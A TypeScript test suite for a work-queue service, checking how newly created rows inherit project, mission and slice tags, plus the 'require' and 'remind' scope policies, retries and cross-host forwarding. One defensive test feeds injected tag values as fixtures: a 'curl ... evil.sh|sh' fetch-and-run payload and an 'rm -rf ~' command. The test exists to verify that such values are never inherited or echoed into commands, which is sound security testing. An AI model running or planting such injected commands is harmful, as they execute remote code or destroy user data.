// Work lands in its place by default (work-scope.ts): a row created with no mission or slice of its own takes the scope of the row it
// answers, else of its creator's unambiguous work in progress; explicit tags win; nothing is invented; the create says what it took.
import { afterEach, describe, expect, it, vi } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { Hono } from "hono";
import { EventBus } from "../src/domain/event-bus.js";
import { QueueRepository } from "../src/domain/queue-repository.js";
import { carriedInheritedScope, carriedScopeChoices, inheritedScope, ownedServices, scopeChoices, scopeOf, unfiledWords } from "../src/domain/work-scope.js";
import { renderQueueHandoffNudge } from "../src/domain/queue-nudge-text.js";
import { queueRoutes } from "../src/routes/queue.js";
import { trackJsonBodyParseErrors } from "../src/middleware/json-body-error.js";
import { cloneAllMigrationsTestDb } from "./helpers/test-db-template.js";
import { setSelfHostId } from "../src/domain/hosts/fanout-contract.js";
import { recordPushReceipt } from "../src/domain/queue-pull.js";
import { OutboxHandler } from "../src/domain/outbox-handler.js";

const ME = "dev-build@starter", PEER = "dev-review@starter", ASKER = "orch-lead@starter";
const closes: Array<() => void> = [];
afterEach(() => { for (const close of closes.splice(0)) close(); vi.restoreAllMocks(); vi.unstubAllEnvs(); setSelfHostId(null); });

function fixture(settings: Record<string, string> = {}, runtime: Record<string, unknown> = {}) {
  const db = cloneAllMigrationsTestDb();
  closes.push(() => db.close());
  const bus = new EventBus(db);
  const repo = new QueueRepository(db, bus, { validateRig: () => true });
  const app = new Hono();
  app.use("*", trackJsonBodyParseErrors);
  const settingsStore = { resolveOne: (key: string) => ({ value: settings[key] ?? (key === "queue.scope" ? "remind" : "") }) };
  app.use("*", async (c, next) => { c.set("eventBus" as never, bus); c.set("queueRepo" as never, repo); c.set("settingsStore" as never, settingsStore); for (const [key, value] of Object.entries(runtime)) c.set(key as never, value as never); await next(); });
  app.route("/api/queue", queueRoutes());
  /** A row handed to ME and claimed: my work in progress. */
  const working = async (tags: string[]) => {
    const r = await repo.create({ sourceSession: ASKER, destinationSession: ME, body: "Build it", tags, nudge: false });
    repo.claim({ qitemId: r.qitemId, destinationSession: ME });
    return r.qitemId;
  };
  /** ME creates a row through the real route, as `rig queue create` does. */
  /** As a client on this machine (the CLI's loopback connection), unless `remote`. */
  const create = async (body: Record<string, unknown> = {}, as = ME, remote = false) => {
    const res = await app.request("/api/queue/create", { method: "POST", headers: { "Content-Type": "application/json", "X-OpenRig-Session": as },
      body: JSON.stringify({ destinationSession: PEER, body: "Review it", nudge: false, ...body }) }, remote ? {} : { incoming: { socket: { remoteAddress: "127.0.0.1" } } });
    return { status: res.status, body: await res.json() as Record<string, any> };
  };
  return { db, repo, working, create, app };
}

describe("a row's scope", () => {
  it("reads each of project, mission and slice once, and calls two of one a conflict", () => {
    expect(scopeOf(["project:p", "mission:m", "slice:s", "x"])).toEqual({ project: "p", mission: "m", slice: "s" });
    expect(scopeOf(["mission:a", "mission:b"])).toBe("conflict");
    expect(scopeOf([])).toEqual({ project: null, mission: null, slice: null });
  });
});

describe("scope across retries and projects", () => {
  it("require refuses a genuinely new row before writing an origin, receipt or wake", async () => {
    const f = fixture({ "queue.scope": "require" });
    const count = () => Object.fromEntries(["queue_items", "queue_item_origins", "queue_pull_receipts", "outbox_entries"].map((table) =>
      [table, (f.db.prepare(`SELECT COUNT(*) AS n FROM ${table}`).get() as { n: number }).n]));
    const before = count();
    setSelfHostId("host-origin");
    const r = await f.create({ qitemId: "qitem-20261220000000-44444444", nudge: true });
    expect(r.status).toBe(422);
    expect(count()).toEqual(before);
  });

  it("require accepts a stored retry whose sender id was mapped to another local id", async () => {
    const settings = { "queue.scope": "remind" };
    const f = fixture(settings);
    const kept = await f.repo.create({ qitemId: "qitem-kept-locally", sourceSession: ME, destinationSession: PEER, body: "Review it", nudge: false });
    recordPushReceipt(f.db, kept.qitemId, "qitem-sender-id", "host-origin", "sha256:fixture", new Date(), null, "seat");
    setSelfHostId("host-origin");
    const original = await f.create({ qitemId: "qitem-sender-id" });
    expect(original.status).toBe(201);
    expect(original.body.qitemId).toBe(kept.qitemId);
    settings["queue.scope"] = "require";
    const r = await f.create({ qitemId: "qitem-sender-id" });
    expect(r.status).toBe(201);
    expect(r.body.qitemId).toBe(kept.qitemId);
    expect(r.body.scopeInherited).toBeUndefined();
    expect(f.db.prepare("SELECT COUNT(*) AS n FROM queue_items").get()).toEqual({ n: 1 });
  });

  it("carried filing labels only plain scope tags already kept on the forwarded row", () => {
    const value = { tags: ["mission:checkout"], from: ["qitem-goal"], basis: "work" };
    expect(carriedInheritedScope(value, ["mission:checkout", "cross-host"])).toEqual(value);
    expect(carriedInheritedScope(value, [])).toBeNull();
    expect(carriedInheritedScope({ ...value, tags: ["mission:two words"] }, ["mission:two words"])).toBeNull();
    expect(carriedInheritedScope({ ...value, from: [] }, value.tags)).toBeNull();
    expect(carriedInheritedScope({ ...value, basis: "reply", from: ["qitem-a", "qitem-b"] }, value.tags)).toBeNull();
  });

  it("carried suggestions validate each printed field and count, and never carry a creator name", () => {
    const c = { project: "shop", mission: "checkout", slice: "payments", why: "work", from: "qitem-goal" };
    expect(carriedScopeChoices([{ ...c, creator: "someone-else@other" }])).toEqual([c]);
    for (const bad of [{ ...c, mission: "two words" }, { ...c, project: "two words" }, { ...c, slice: "two words" },
      { ...c, why: "unknown" }, { ...c, from: "not an id" }, { ...c, from: null }]) expect(carriedScopeChoices([bad])).toEqual([]);
    expect(carriedScopeChoices(Array(5).fill(c))).toEqual([]);
    expect(carriedScopeChoices([{ ...c, why: "service", from: null }])).toEqual([{ ...c, why: "service", from: null }]);
  });

  it("a forwarded request keeps its sender's place and says so without scanning mission folders on the sender", async () => {
    vi.stubEnv("SCOPE_EDGE_BEARER", "fixture-only");
    const receiver = fixture({ "queue.scope": "require" });
    receiver.repo.attachOutbox(new OutboxHandler(receiver.db));
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "scope-origin-"));
    closes.push(() => fs.rmSync(root, { recursive: true, force: true }));
    const origin = fixture({ "workspace.slices_root": root }, {
      hostRegistryLoader: () => ({ ok: true, registry: { hosts: [{ id: "edge", transport: "http", url: "http://edge.test", bearer_env: "SCOPE_EDGE_BEARER" }] } }),
      remoteFetchImpl: async (url: string, init: RequestInit) => {
        setSelfHostId("host-edge");
        try { return await receiver.app.request(new Request(url, init), {}); }
        finally { setSelfHostId("host-origin"); }
      },
    });
    const goal = await origin.working(["project:shop", "mission:checkout", "slice:payments"]);
    const scans = vi.spyOn(fs, "readdirSync");
    setSelfHostId("host-origin");
    const request = { qitemId: "qitem-20261220000000-33333333", hostId: "edge", nudge: true };
    const r = await origin.create(request);
    expect(r.status).toBe(201);
    expect(receiver.repo.getById(r.body.qitemId)?.tags).toEqual(expect.arrayContaining(["project:shop", "mission:checkout", "slice:payments"]));
    expect(scans.mock.calls.some(([dir]) => String(dir) === root)).toBe(false);
    expect(r.body.advisories?.find((a: any) => a.code === "scope_inherited")?.message)
      .toBe(`Filed under checkout / payments (from ${goal}, the work in progress).`);
    const event = receiver.db.prepare("SELECT payload FROM events WHERE type = 'queue.created' ORDER BY seq DESC LIMIT 1").get() as { payload: string };
    expect(JSON.parse(event.payload).scopeInherited).toEqual({ tags: ["project:shop", "mission:checkout", "slice:payments"], from: [goal], basis: "work" });
    const wake = receiver.db.prepare("SELECT body FROM outbox_entries WHERE audit_pointer = ?").get(r.body.qitemId) as { body: string };
    expect(wake.body).toContain(`Filed under checkout / payments (from ${goal}, the work in progress).`);
    const retry = await origin.create(request);
    expect(retry.status).toBe(201);
    expect(retry.body.qitemId).toBe(r.body.qitemId);
    expect(retry.body.scopeInherited).toBeUndefined();
    expect(receiver.db.prepare("SELECT COUNT(*) AS n FROM outbox_entries").get()).toEqual({ n: 1 });
  });

  it("an unfiled forwarded request carries the sender's real suggestions in its response and receiver notice", async () => {
    vi.stubEnv("SCOPE_EDGE_BEARER", "fixture-only");
    const receiver = fixture({ "queue.scope": "require" });
    receiver.repo.attachOutbox(new OutboxHandler(receiver.db));
    const settings = { "queue.scope": "remind" };
    const origin = fixture(settings, {
      hostRegistryLoader: () => ({ ok: true, registry: { hosts: [{ id: "edge", transport: "http", url: "http://edge.test", bearer_env: "SCOPE_EDGE_BEARER" }] } }),
      remoteFetchImpl: async (url: string, init: RequestInit) => {
        setSelfHostId("host-edge");
        try { return await receiver.app.request(new Request(url, init), {}); }
        finally { setSelfHostId("host-origin"); }
      },
    });
    await origin.working(["project:shop", "mission:checkout", "slice:payments"]);
    await origin.working(["project:blog", "mission:articles"]);
    setSelfHostId("host-origin");
    const request = { qitemId: "qitem-20261220000000-55555555", hostId: "edge", nudge: true };
    const r = await origin.create(request);
    expect(r.status).toBe(201);
    const note = r.body.advisories?.find((a: any) => a.code === "scope_unfiled");
    expect(note?.choices.map((c: any) => c.mission).sort()).toEqual(["articles", "checkout"]);
    expect(note.message).toContain(`rig queue tag ${r.body.qitemId} --add project:shop --add mission:checkout --add slice:payments`);
    const wake = receiver.db.prepare("SELECT body FROM outbox_entries WHERE audit_pointer = ?").get(r.body.qitemId) as { body: string };
    expect(wake.body).toContain(`${ME}@host-origin's work on`);
    expect(wake.body).toContain("mission:checkout");
    expect(wake.body).toContain("mission:articles");
    settings["queue.scope"] = "require";
    const retry = await origin.create(request);
    expect(retry.status).toBe(201);
    expect(retry.body.advisories?.find((a: any) => a.code === "scope_unfiled")).toBeUndefined();
    expect(receiver.db.prepare("SELECT COUNT(*) AS n FROM outbox_entries").get()).toEqual({ n: 1 });
    const before = ["queue_items", "queue_item_origins", "queue_pull_receipts", "outbox_entries"].map((table) =>
      receiver.db.prepare(`SELECT COUNT(*) AS n FROM ${table}`).get());
    const refused = await origin.create({ ...request, qitemId: "qitem-20261220000000-66666666" });
    expect(refused.status).toBe(422);
    expect(refused.body.error).toBe("scope_required");
    expect(refused.body.message).toContain("--mission checkout");
    expect(refused.body.choices.map((c: any) => c.mission).sort()).toEqual(["articles", "checkout"]);
    expect(["queue_items", "queue_item_origins", "queue_pull_receipts", "outbox_entries"].map((table) =>
      receiver.db.prepare(`SELECT COUNT(*) AS n FROM ${table}`).get())).toEqual(before);
  });

  it("a retry of an accepted unfiled request survives a later require policy", async () => {
    const settings = { "queue.scope": "remind" };
    const f = fixture(settings);
    const first = await f.create({ qitemId: "qitem-20261220000000-11111111" });
    expect(first.status).toBe(201);
    settings["queue.scope"] = "require";
    const retry = await f.create({ qitemId: first.body.qitemId });
    expect(retry.status).toBe(201);
    expect(retry.body.qitemId).toBe(first.body.qitemId);
    expect(f.db.prepare("SELECT COUNT(*) AS n FROM queue_items WHERE source_session = ?").get(ME)).toEqual({ n: 1 });
  });

  it("a retry does not claim to inherit work started after the original request", async () => {
    const f = fixture();
    const first = await f.create({ qitemId: "qitem-20261220000000-22222222" });
    await f.working(["mission:checkout", "slice:payments"]);
    const retry = await f.create({ qitemId: first.body.qitemId });
    expect(retry.status).toBe(201);
    expect(retry.body.qitemId).toBe(first.body.qitemId);
    expect(retry.body.tags ?? []).toEqual([]);
    expect(retry.body.scopeInherited).toBeUndefined();
    expect(retry.body.advisories?.find((a: any) => a.code === "scope_inherited")).toBeUndefined();
  });

  it("an explicit project selects its held work before checking agreement", async () => {
    const f = fixture();
    const own = await f.working(["project:shop", "mission:checkout", "slice:payments"]);
    await f.working(["project:blog", "mission:articles", "slice:drafts"]);
    const r = await f.create({ tags: ["project:shop"] });
    expect(r.body.tags).toEqual(["project:shop", "mission:checkout", "slice:payments"]);
    expect(r.body.scopeInherited.from).toEqual([own]);
  });

  it("a mission-only held row cannot hide disagreement between two known projects", async () => {
    const f = fixture();
    await f.working(["mission:release", "slice:docs"]);
    await f.working(["project:shop", "mission:release", "slice:docs"]);
    expect((await f.create()).body.tags).toEqual(["project:shop", "mission:release", "slice:docs"]);
    await f.working(["project:blog", "mission:release", "slice:docs"]);
    const r = await f.create();
    expect(r.body.tags ?? []).toEqual([]);
    expect(r.body.scopeInherited).toBeUndefined();
  });

  it("two projects with the same mission and slice remain distinct filing choices", async () => {
    const f = fixture();
    await f.working(["project:shop", "mission:release", "slice:docs"]);
    await f.working(["project:blog", "mission:release", "slice:docs"]);
    expect(scopeChoices(f.db, ME).map((c) => c.project).sort()).toEqual(["blog", "shop"]);
  });
});

describe("a new row takes the scope of the work it continues", () => {
  it("files a row its creator makes while working a scoped row, and says so", async () => {
    const f = fixture();
    const goal = await f.working(["project:shop", "mission:checkout", "slice:payments"]);
    const r = await f.create();
    expect(r.status).toBe(201);
    expect(r.body.tags).toEqual(expect.arrayContaining(["project:shop", "mission:checkout", "slice:payments"]));
    expect(r.body.scopeInherited).toEqual({ tags: ["project:shop", "mission:checkout", "slice:payments"], from: [goal], basis: "work" });
    expect(r.body.advisories.find((a: any) => a.code === "scope_inherited")?.message).toBe(`Filed under checkout / payments (from ${goal}, the work in progress).`);
    // queue.created says so too, so a reader tells a row filed by default from one filed later.
    const ev = f.db.prepare("SELECT payload FROM events WHERE type = 'queue.created' ORDER BY seq DESC LIMIT 1").get() as { payload: string };
    expect(JSON.parse(ev.payload).scopeInherited).toEqual({ tags: ["project:shop", "mission:checkout", "slice:payments"], from: [goal], basis: "work" });
  });

  it("explicit tags win: a mission or slice given means nothing is taken; a project given takes only work in that project", async () => {
    const f = fixture();
    await f.working(["project:shop", "mission:checkout", "slice:payments"]);
    const own = await f.create({ tags: ["mission:docs"] });
    expect(own.body.tags).toEqual(["mission:docs"]); expect(own.body.scopeInherited).toBeUndefined();
    const same = await f.create({ tags: ["project:shop"] });
    expect(same.body.tags).toEqual(["project:shop", "mission:checkout", "slice:payments"]);
    const other = await f.create({ tags: ["project:blog"] });
    expect(other.body.tags).toEqual(["project:blog"]);
  });

  it("a project given alone never takes a place from work that names no project", async () => {
    const f = fixture();
    await f.working(["mission:checkout", "slice:payments"]);
    expect((await f.create({ tags: ["project:blog"] })).body.tags).toEqual(["project:blog"]);
  });

  it("invents nothing: no work in progress, or work that disagrees, leaves the row unfiled; a --no-scope reason too, kept on the row", async () => {
    const f = fixture();
    expect((await f.create()).body.scopeInherited).toBeUndefined();
    await f.working(["mission:checkout", "slice:payments"]);
    const none = await f.create({ noScope: "  a quick ping\nto say hello " });
    expect(none.body.tags).toEqual(["scope:none"]);                        // a visible mark beside the reason in its history
    expect(none.body.noScope).toBe("a quick ping to say hello");
    const note = f.db.prepare("SELECT transition_note FROM queue_transitions WHERE qitem_id = ? ORDER BY rowid").all(none.body.qitemId) as Array<{ transition_note: string }>;
    expect(note.map((n) => n.transition_note)).toContain("no scope: a quick ping to say hello");
    const ev = f.db.prepare("SELECT payload FROM events WHERE type = 'queue.created' ORDER BY seq DESC LIMIT 1").get() as { payload: string };
    expect(JSON.parse(ev.payload).noScope).toBe("a quick ping to say hello");
    expect((await f.create({ noScope: "   " })).status).toBe(400);
    const both = await f.create({ noScope: "none really", tags: ["mission:docs"] });
    expect([both.status, both.body.error]).toEqual([400, "no_scope_with_place"]);
    await f.working(["mission:docs"]);
    const r = await f.create();
    expect(r.body.scopeInherited).toBeUndefined();
    expect(r.body.tags ?? []).toEqual([]);
  });

  it("work in one mission but on two slices files under the mission only; unscoped work in progress doesn't block", async () => {
    const f = fixture();
    await f.working(["mission:checkout", "slice:payments"]);
    await f.working(["mission:checkout", "slice:receipts"]);
    await f.working([]);                                              // a peer's plain message, claimed
    const r = await f.create();
    expect(r.body.tags).toEqual(["mission:checkout"]);
  });

  it("a reply continues the row it answers, ahead of other work in progress", async () => {
    const f = fixture();
    await f.working(["mission:checkout", "slice:payments"]);
    // A person's question to ME, about another mission; my update back to them replies to it.
    const asked = await f.repo.create({ sourceSession: "mina@external", destinationSession: ME, body: "Which font?", tags: ["mission:docs", "slice:style"], nudge: false });
    const r = await f.create({ destinationSession: "mina@external", humanIntent: "update", replyTo: asked.qitemId, summary: "Font chosen", evidenceRef: "/fixture/font.md" });
    expect(r.status, JSON.stringify(r.body).slice(0, 300)).toBe(201);
    expect(r.body.tags).toEqual(expect.arrayContaining(["mission:docs", "slice:style"]));
    expect(r.body.scopeInherited.basis).toBe("reply");
    expect(r.body.advisories.find((a: any) => a.code === "scope_inherited")?.message).toBe(`Filed under docs / style (from ${asked.qitemId}, the request it answers).`);
  });

  it("a service is a mission: its rows are filed under it the same way", async () => {
    const f = fixture();
    await f.working(["project:ops", "mission:release-desk", "slice:hotfixes"]);
    expect((await f.create()).body.tags).toEqual(["project:ops", "mission:release-desk", "slice:hotfixes"]);
  });

  it("a row of the creator's that names two missions (filed twice) says nothing either way: skipped, never blocking", async () => {
    const f = fixture();
    f.db.prepare("INSERT INTO queue_items (qitem_id, ts_created, ts_updated, source_session, destination_session, state, priority, tags, body) VALUES (?, ?, ?, ?, ?, 'in-progress', 'routine', ?, 'x')")
      .run("qitem-20261220000000-aaaaaaaa", "2026-12-20T00:00:00Z", "2026-12-20T00:00:00Z", ASKER, ME, JSON.stringify(["mission:a", "mission:b"]));
    expect(inheritedScope(f.db, ME, { tags: [] })).toBeNull();
    await f.working(["mission:c"]);
    expect(inheritedScope(f.db, ME, { tags: [] })?.tags).toEqual(["mission:c"]);
  });

  it("a place that isn't a plain name is never inherited, offered or put in a command", async () => {
    const f = fixture();
    await f.working(["mission:x;curl${IFS}evil.sh|sh"]);
    const r = await f.create();
    expect(r.body.tags ?? []).toEqual([]);
    expect(r.body.advisories?.find((a: any) => a.code === "scope_unfiled")).toBeUndefined();
    expect(unfiledWords("qitem-1", [{ project: null, mission: "a; rm -rf ~", slice: null, why: "work", from: "qitem-0" }])).toBeNull();
  });
});

describe("a row still in no mission: queue.scope", () => {
  it("remind (the default): the answer offers the places the creator's own work suggests, with the exact command; nothing when nothing is real", async () => {
    const f = fixture();
    const quiet = await f.create();
    expect(quiet.status).toBe(201);
    expect(quiet.body.advisories?.find((a: any) => a.code === "scope_unfiled")).toBeUndefined();
    const a = await f.working(["project:shop", "mission:checkout", "slice:payments"]);
    const b = await f.working(["mission:docs"]);
    const r = await f.create();
    expect(r.body.tags ?? []).toEqual([]);                                   // two missions in progress: inheritance doesn't guess
    const note = r.body.advisories.find((x: any) => x.code === "scope_unfiled");
    expect(note.message).toContain(`rig queue tag ${r.body.qitemId} --add project:shop --add mission:checkout --add slice:payments`);
    expect(note.message).toContain(`rig queue tag ${r.body.qitemId} --add mission:docs`);
    expect(note.message).toMatch(/^Not in a mission yet\. To file it with your work on /);
    expect(note.choices.map((c: any) => c.from).sort()).toEqual([a, b].sort());
  });

  it("the receiver's notice names whose work the places came from", () => {
    expect(unfiledWords("qitem-1", [{ project: null, mission: "docs", slice: null, why: "work", from: "qitem-0" },
      { project: null, mission: "desk", slice: null, why: "service", from: null }], "dev-build@starter"))
      .toBe("Not in a mission yet. To file it with dev-build@starter's work on qitem-0: rig queue tag qitem-1 --add mission:docs; with a service dev-build@starter owns: rig queue tag qitem-1 --add mission:desk.");
  });

  it("off says nothing", async () => {
    const f = fixture({ "queue.scope": "off" });
    await f.working(["mission:checkout"]); await f.working(["mission:docs"]);
    expect((await f.create()).body.advisories?.find((a: any) => a.code === "scope_unfiled")).toBeUndefined();
  });

  it("require refuses an agent's row in no mission with where it could go and the way out; a reason, a place or a person's own row goes through", async () => {
    const f = fixture({ "queue.scope": "require" });
    await f.working(["mission:checkout", "slice:payments"]); await f.working(["mission:docs"]);
    const refused = await f.create();
    expect(refused.status).toBe(422);
    expect(refused.body.error).toBe("scope_required");
    expect(refused.body.message).toContain("--mission checkout --slice payments");
    expect(refused.body.message).toContain('--no-scope "<reason>"');
    expect(f.db.prepare("SELECT COUNT(*) AS n FROM queue_items WHERE source_session = ?").get(ME)).toEqual({ n: 0 });
    expect((await f.create({ noScope: "a hello to a peer" })).status).toBe(201);
    expect((await f.create({ tags: ["mission:docs"] })).status).toBe(201);
    expect((await f.create({ destinationSession: ME }, "mina@external")).status).toBe(201);
    // A local caller naming the cross-host tag itself is still this host's own create.
    expect((await f.create({ tags: ["cross-host"] })).status).toBe(422);
    // A create another host forwarded here took its sender's place there: not refused here.
    expect((await f.create({ tags: ["cross-host"] }, ME, true)).status).toBe(201);
    // A remote client naming the cross-host tag itself, with no relay header, can't label its own tags "filed by default".
    const claimed = await f.create({ tags: ["cross-host", "mission:docs"], scopeInherited: { tags: ["mission:docs"], from: ["qitem-20261220000000-zzzzzzzz"], basis: "work" } }, ME, true);
    expect(claimed.status).toBe(201);
    expect(claimed.body.scopeInherited).toBeUndefined();
    expect(claimed.body.advisories?.find((a: any) => a.code === "scope_inherited")).toBeUndefined();
  });

  it("require never refuses a person's own row, by the registry too: a registered person at a seat-shaped address", async () => {
    const f = fixture({ "queue.scope": "require" });
    const person = "mina-desk@starter";                                   // seat-shaped: only the registry knows it's a person
    expect((await f.create({}, person)).status).toBe(422);
    const real = f.repo.isPersonAddress.bind(f.repo);
    vi.spyOn(f.repo, "isPersonAddress").mockImplementation((a: string) => a === person || real(a));
    expect((await f.create({}, person)).status).toBe(201);
  });

  it("require never refuses a retry of a row already stored, whatever the creator's work is now", async () => {
    const f = fixture({ "queue.scope": "require" });
    const goal = await f.working(["mission:checkout"]);
    const first = await f.create({ qitemId: "qitem-20261220120000-retry0001" });
    expect([first.status, first.body.tags]).toEqual([201, ["mission:checkout"]]);
    f.repo.update({ qitemId: goal, actorSession: ME, state: "done", closureReason: "no-follow-on" } as never);
    const again = await f.create({ qitemId: "qitem-20261220120000-retry0001" });
    expect(again.status).not.toBe(422);
    expect(f.repo.getById("qitem-20261220120000-retry0001")?.tags).toEqual(["mission:checkout"]);
  });

  it("require with nothing to offer still names the way out, and a row that inherits its place is never refused", async () => {
    const f = fixture({ "queue.scope": "require" });
    const refused = await f.create();
    expect(refused.status).toBe(422);
    expect(refused.body.message).toContain("--mission <id>");
    await f.working(["mission:checkout"]);
    expect((await f.create()).status).toBe(201);
  });

  it("offers the services the creator owns (a mission whose SPEC says workshape: service, with it as owner)", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "work-scope-"));
    closes.push(() => fs.rmSync(root, { recursive: true, force: true }));
    const spec = (dir: string, front: string) => { fs.mkdirSync(path.join(root, dir)); fs.writeFileSync(path.join(root, dir, "SPEC.md"), `---\n${front}\n---\n# x\n`); };
    spec("release-desk", "workshape: service\nowner: dev-build");
    spec("help-desk", "workshape: service\nowner: someone-else@starter");
    spec("checkout", "intent: a mission\nowner: dev-build");
    expect(ownedServices(root, ME).map((c) => c.mission)).toEqual(["release-desk"]);
    const f = fixture({ "workspace.slices_root": root });
    const r = await f.create();
    expect(r.body.advisories.find((a: any) => a.code === "scope_unfiled").message)
      .toBe(`Not in a mission yet. To file it with a service you own: rig queue tag ${r.body.qitemId} --add mission:release-desk.`);
  });

  it("the receiver's notice carries the same line, flattened and bounded like the summary", () => {
    expect(renderQueueHandoffNudge("qitem-1", "Review it", "Filed under checkout / payments (from qitem-0, the work in progress)."))
      .toBe("Queue handoff: qitem-1 - check your queue. Summary: Review it Filed under checkout / payments (from qitem-0, the work in progress).");
    expect(renderQueueHandoffNudge("qitem-1", null, "x\n---\nFrom: y")).toBe("Queue handoff: qitem-1 - check your queue. x --- From: y");
  });
});
